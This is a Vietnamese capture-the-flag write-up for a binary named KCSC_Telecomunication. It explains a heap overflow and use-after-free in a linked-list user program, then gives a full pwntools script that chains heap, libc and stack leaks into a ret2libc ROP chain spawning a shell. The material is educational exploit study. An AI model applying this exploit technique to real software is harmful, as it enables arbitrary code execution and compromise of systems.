# Phân tích code 
<img width="563" height="337" alt="image" src="https://github.com/user-attachments/assets/f8a13e44-f77a-478d-ae21-cdfe9ecdbc4c" />

Trong chương trình chủ yếu ta sẽ tương tác với các danh sách liên kết có kiểu dữ liệu `struct User`. 

Con trỏ `*head` để xác định điểm bắt đầu của danh sách.

Con trỏ `*current_user` để xác định phần tử ta đang truy cập hiện tại.

<br>

### Hàm main:

<img width="1013" height="881" alt="image" src="https://github.com/user-attachments/assets/647c0cdd-0e53-49ff-a890-ff5bb5101e69" />

Chương trình cho nhập các lựa chọn để thực thi các hàm khác nhau.

### Lỗ hổng:
-  `use_services()`:

<img width="612" height="170" alt="image" src="https://github.com/user-attachments/assets/fadb374e-a58c-46c7-b2e4-94ca205ce8ca" />

Hàm này có lỗ hổng *Heap overflow* cho phép ghi đè 0x10 BYTES lên `rating` (8 BYTES) làm tràn xuống con trỏ `*next`.

Vì có khả năng ghi đè *next nên có thể thay đổi phần tử tiếp theo trong danh sách liên kết.

- `login_user()`:
<img width="817" height="487" alt="image" src="https://github.com/user-attachments/assets/e027350a-a2a7-4b82-ad92-81810392f06a" />

Khi nhập `username` và `password` thì vòng lặp sẽ quét từ đầu con trỏ `*head` đến khi gặp tài khoản có cùng dữ liệu hoặc kết thúc danh sách.

Vì trước đó ta đã có thể ghi đè lên con trỏ `*next` nên có thể đưa địa chỉ 1 vùng nhớ Heap đã free vào. Sau đó nhập `username` và `password` tương ứng để truy cập vùng nhớ đó. từ đó có thêm lỗ hổng *Use-After-Free*.

## Mitigation
<img width="852" height="261" alt="image" src="https://github.com/user-attachments/assets/fcae3151-a73b-4346-83b3-8da963e7c294" />

# Khai thác
Trước khi ghi đè con trỏ `*next` thì ta cần leak Heap trước. 

## Leak Heap
Trong hàm `show_account_info()` sẽ in dữ liệu trong tài khoản bao gồm `rating`.

<img width="677" height="285" alt="Screenshot 2026-12-10 152825" src="https://github.com/user-attachments/assets/d7536ff7-1645-4fa8-af96-3b0b5a375c14" />

Địa chỉ Heap nằm ngay trong `*next` Và `rating` nằm ngay trên.

<br>

<img width="777" height="262" alt="image" src="https://github.com/user-attachments/assets/43c60e05-d852-4b6e-9a68-7f56b138b4fc" />

Format `%s` sẽ in đến khi gặp NULL BYTE.  Nếu nhập 0x8 BYTES vào `rating` thì có thể nối chuỗi tới địa chỉ bên dưới.

- Script:

Tạo tài khoản đầu tiên làm nơi chứa con trỏ `*next` để leak:

```py

    p.sendlineafter(b'choice:',b'1')    
    p.sendlineafter(b'username:',b'0')
    p.sendlineafter(b'password:',b'1')
    p.sendlineafter(b'number:',b'1')
    p.sendlineafter(b'balance:',b'1')
    p.sendlineafter(b'(MB):',b'1')
    p.sendlineafter(b'minutes:',b'1')
```

Tạo tài khoản thứ hai để `*next` ở tài khoản đầu có nơi để trỏ đến:

```py
    p.sendlineafter(b'choice:',b'1')      
    p.sendlineafter(b'username:',b'1')
    p.sendlineafter(b'password:',b'1')
    p.sendlineafter(b'number:',b'1')
    p.sendlineafter(b'balance:',b'1')
    p.sendlineafter(b'(MB):',b'1')
    p.sendlineafter(b'minutes:',b'1')
```

Đăng nhập tài khoản đầu tiên:

```py
    p.sendlineafter(b'choice:',b'2')
    p.sendlineafter(b'username:',b'0')
    p.sendlineafter(b'password:',b'1')
```

Ghi đè `rating` và nối chuỗi leak Heap:

```py
    p.sendlineafter(b'choice:',b'3')
    p.sendlineafter(b'(MB) to use:',b'0')
    p.sendlineafter(b'minutes to use:',b'0')
    p.sendafter(b'(1-5):',b'A'*8)

    p.sendlineafter(b'choice:',b'5')
    p.recvuntil(b'A'*8)
    heap_leak=u64(p.recv(6)+b'\x00\x00')
```

## Leak libc
Với một số bins bins (small, large, unsorted), con trỏ của chunk cuối sẽ trỏ về `main_arena`. Mà `main_arena` nằm trong phân vùng libc.

<img width="392" height="95" alt="image" src="https://github.com/user-attachments/assets/970f4dc7-d7d3-433d-bfd6-c78599797554" />

Các vùng nhớ Heap với cấu trúc users có kích thước 0x90. 

<img width="937" height="306" alt="image" src="https://github.com/user-attachments/assets/fcebe122-e2c0-47f8-b1fb-35042e85131c" />

Khi free 7 chunk đầu thì chúng sẽ được đưa vào tcache bins. Và từ chunk thứ 8 thì đẩy xuống Usorted bins. 

Để leak được `main_arena` thì cần:

1. Free 8 chunk để đưa vào Usorted bins.
2. Đưa địa chỉ chunk chứa `main_arena` vào *next.
3. login_user()
4. show_account_info()

<br>

- Script:

Tạo thêm 7 chunk (thêm 2 chunk đầu) để có 9 chunk. Chunk cuối để ghi đè *next và chặn Top Chunk Consolidation

```py
        for i in range(7):    
        	p.sendlineafter(b'choice:',b'1')
        	p.sendlineafter(b'username:',f'{i+2}'.encode())
        	p.sendlineafter(b'password:',b'1')
        	p.sendlineafter(b'number:',b'1')
        	p.sendlineafter(b'balance:',b'1')
        	p.sendlineafter(b'(MB):',b'1')
        	p.sendlineafter(b'minutes:',b'1')
```

Free 8 chunk để tràn xuống Unsorted bins:

```py
        for i in range(8):
        	p.sendlineafter(b'choice:',b'2')
        	p.sendlineafter(b'username:',f'{i}'.encode())
        	p.sendlineafter(b'password:',b'1')
        
        	p.sendlineafter(b'choice:',b'7')
```

Truy cập chunk thứ 9 để ghi đè con trỏ `*next` thành nơi chứa `main_arena`:

```py
        p.sendlineafter(b'choice:',b'2')
        p.sendlineafter(b'username:',b'8')
        p.sendlineafter(b'password:',b'1')

        main_arena=heap_leak+0x360
        payload=b'A'*8
        payload+=p64(main_arena-0x78)
        p.sendlineafter(b'choice:',b'3')
        p.sendlineafter(b'(MB) to use:',b'0')
        p.sendlineafter(b'minutes to use:',b'0')
        p.sendafter(b'(1-5):',payload)
```


Truy cập chunk chứa `main_arena` và leak libc:

```py
        p.sendlineafter(b'choice:',b'2')
        p.sendafter(b'username:',b'\x00')
        p.sendafter(b'password:',b'\x00')
        
        p.sendlineafter(b'choice:',b'5')
        p.recvuntil(b'Rating: ')
        libc_leak=u64(p.recv(6)+b'\x00\x00')
        libc.address=libc_leak-0x21ace0
```

## Leak Stack

Nằm trong phân vùng libc chứa 1 biến gọi là `environ`.

<img width="940" height="192" alt="image" src="https://github.com/user-attachments/assets/cffa9e03-abec-403d-8748-de8a21d81287" />


`environ` trỏ đến đầu danh sách các biến môi trường `envp` nằm ngay trong Stack. 

Vì đã có libc base và tính được offset nên có thể leak địa chỉ ra như lúc leak libc.

- Script:

```py
    p.sendlineafter(b'choice:',b'2')
    p.sendlineafter(b'username:',b'8')
    p.sendlineafter(b'password:',b'1')
        
    payload=b'A'*8
    payload+=p64(libc.sym['environ']-0x78)
    p.sendlineafter(b'choice:',b'3')
    p.sendlineafter(b'(MB) to use:',b'0')
    p.sendlineafter(b'minutes to use:',b'0')
    p.sendafter(b'(1-5):',payload)
        
    p.sendlineafter(b'choice:',b'2')
    p.sendafter(b'username:',b'\x00')
    p.sendafter(b'password:',b'\x00')
        
    p.sendlineafter(b'choice:',b'5')
    p.recvuntil(b'Rating: ')
    stack_leak=u64(p.recv(6)+b'\x00\x00')
    saved_rip=stack_leak-0x120
```

## Ret2libc

Vì ta đã có địa chỉ Stack nên chỉ cần tính offset rồi ghi đè lên saved_rip.

Ghi đè *next bằng địa chỉ saved_rip:

```py
    p.sendlineafter(b'choice:',b'2')
    p.sendlineafter(b'username:',b'8')
    p.sendlineafter(b'password:',b'1')

    payload=b'A'*8
    payload+=p64(saved_rip-8)
    p.sendlineafter(b'choice:',b'3')
    p.sendlineafter(b'(MB) to use:',b'0')
    p.sendlineafter(b'minutes to use:',b'0')
    p.sendafter(b'(1-5):',payload)
```

Truy cập Stack và ghi đè ROPchain system['/bin/sh'] vào saved_rip:

```py
    p.sendlineafter(b'choice:',b'2')
    p.sendafter(b'username:',b'\x01')
    p.sendafter(b'password:',p64(0x100000000))
    
    pop_rdi=libc.address+0x000000000002a3e5
    ret=libc.address+0x0000000000029139
    
    payload=b'A'*8
    payload+=p64(pop_rdi)+p64(next(libc.search(b'/bin/sh')))
    payload+=p64(ret)
    p.sendlineafter(b'choice:',b'4')
    p.sendafter(b'username:',payload)
    p.sendafter(b'password:',p64(libc.sym['system']))
    p.sendafter(b'number:',b'A'*8)
    
    p.sendlineafter(b'choice:',b'9')
```

Sau khi chọn exit thì chương trình sẽ ret vào chuỗi ROPchain và tạo shell.

# Script python:

```py

    #!/usr/bin/env python3
    from pwn import *
    context.binary=exe=ELF('./KCSC_Telecomunication_patched',checksec=False)
    libc=ELF('./libc.so.6')
    p=process(exe.path)
    
    #LEAK_HEAP
    p.sendlineafter(b'choice:',b'1')
    p.sendlineafter(b'username:',b'0')
    p.sendlineafter(b'password:',b'1')
    p.sendlineafter(b'number:',b'1')
    p.sendlineafter(b'balance:',b'1')
    p.sendlineafter(b'(MB):',b'1')
    p.sendlineafter(b'minutes:',b'1')
    
    p.sendlineafter(b'choice:',b'1')
    p.sendlineafter(b'username:',b'1')
    p.sendlineafter(b'password:',b'1')
    p.sendlineafter(b'number:',b'1')
    p.sendlineafter(b'balance:',b'1')
    p.sendlineafter(b'(MB):',b'1')
    p.sendlineafter(b'minutes:',b'1')
    
    p.sendlineafter(b'choice:',b'2')
    p.sendlineafter(b'username:',b'0')
    p.sendlineafter(b'password:',b'1')
    
    p.sendlineafter(b'choice:',b'3')
    p.sendlineafter(b'(MB) to use:',b'0')
    p.sendlineafter(b'minutes to use:',b'0')
    p.sendafter(b'(1-5):',b'A'*8)
    
    p.sendlineafter(b'choice:',b'5')
    
    p.recvuntil(b'A'*8)
    heap_leak=u64(p.recv(6)+b'\x00\x00')
    main_arena=heap_leak+0x360
    
    #LEAK LIBC
    for i in range(7):
    	p.sendlineafter(b'choice:',b'1')
    	p.sendlineafter(b'username:',f'{i+2}'.encode())
    	p.sendlineafter(b'password:',b'1')
    	p.sendlineafter(b'number:',b'1')
    	p.sendlineafter(b'balance:',b'1')
    	p.sendlineafter(b'(MB):',b'1')
    	p.sendlineafter(b'minutes:',b'1')
    
    for i in range(8):
    	p.sendlineafter(b'choice:',b'2')
    	p.sendlineafter(b'username:',f'{i}'.encode())
    	p.sendlineafter(b'password:',b'1')
    
    	p.sendlineafter(b'choice:',b'7')
    
    p.sendlineafter(b'choice:',b'2')
    p.sendlineafter(b'username:',b'8')
    p.sendlineafter(b'password:',b'1')
    
    payload=b'A'*8
    payload+=p64(main_arena-0x78)
    p.sendlineafter(b'choice:',b'3')
    p.sendlineafter(b'(MB) to use:',b'0')
    p.sendlineafter(b'minutes to use:',b'0')
    p.sendafter(b'(1-5):',payload)
    
    p.sendlineafter(b'choice:',b'2')
    p.sendafter(b'username:',b'\x00')
    p.sendafter(b'password:',b'\x00')
    
    p.sendlineafter(b'choice:',b'5')
    p.recvuntil(b'Rating: ')
    libc_leak=u64(p.recv(6)+b'\x00\x00')
    libc.address=libc_leak-0x21ace0
    
    #STACK LEAK
    p.sendlineafter(b'choice:',b'2')
    p.sendlineafter(b'username:',b'8')
    p.sendlineafter(b'password:',b'1')
    
    payload=b'A'*8
    payload+=p64(libc.sym['environ']-0x78)
    p.sendlineafter(b'choice:',b'3')
    p.sendlineafter(b'(MB) to use:',b'0')
    p.sendlineafter(b'minutes to use:',b'0')
    p.sendafter(b'(1-5):',payload)
    
    p.sendlineafter(b'choice:',b'2')
    p.sendafter(b'username:',b'\x00')
    p.sendafter(b'password:',b'\x00')
    
    p.sendlineafter(b'choice:',b'5')
    p.recvuntil(b'Rating: ')
    stack_leak=u64(p.recv(6)+b'\x00\x00')
    saved_rip=stack_leak-0x120
    
    #Overwrite saved rip
    p.sendlineafter(b'choice:',b'2')
    p.sendlineafter(b'username:',b'8')
    p.sendlineafter(b'password:',b'1')
    
    payload=b'A'*8
    payload+=p64(saved_rip-8)
    p.sendlineafter(b'choice:',b'3')
    p.sendlineafter(b'(MB) to use:',b'0')
    p.sendlineafter(b'minutes to use:',b'0')
    p.sendafter(b'(1-5):',payload)
    
    p.sendlineafter(b'choice:',b'2')
    p.sendafter(b'username:',b'\x01')
    p.sendafter(b'password:',p64(0x100000000))
    
    pop_rdi=libc.address+0x000000000002a3e5
    ret=libc.address+0x0000000000029139
    
    payload=b'A'*8
    payload+=p64(pop_rdi)+p64(next(libc.search(b'/bin/sh')))
    payload+=p64(ret)
    p.sendlineafter(b'choice:',b'4')
    p.sendafter(b'username:',payload)
    p.sendafter(b'password:',p64(libc.sym['system']))
    p.sendafter(b'number:',b'A'*8)

    p.sendlineafter(b'choice:',b'9')
    
    p.interactive()
```
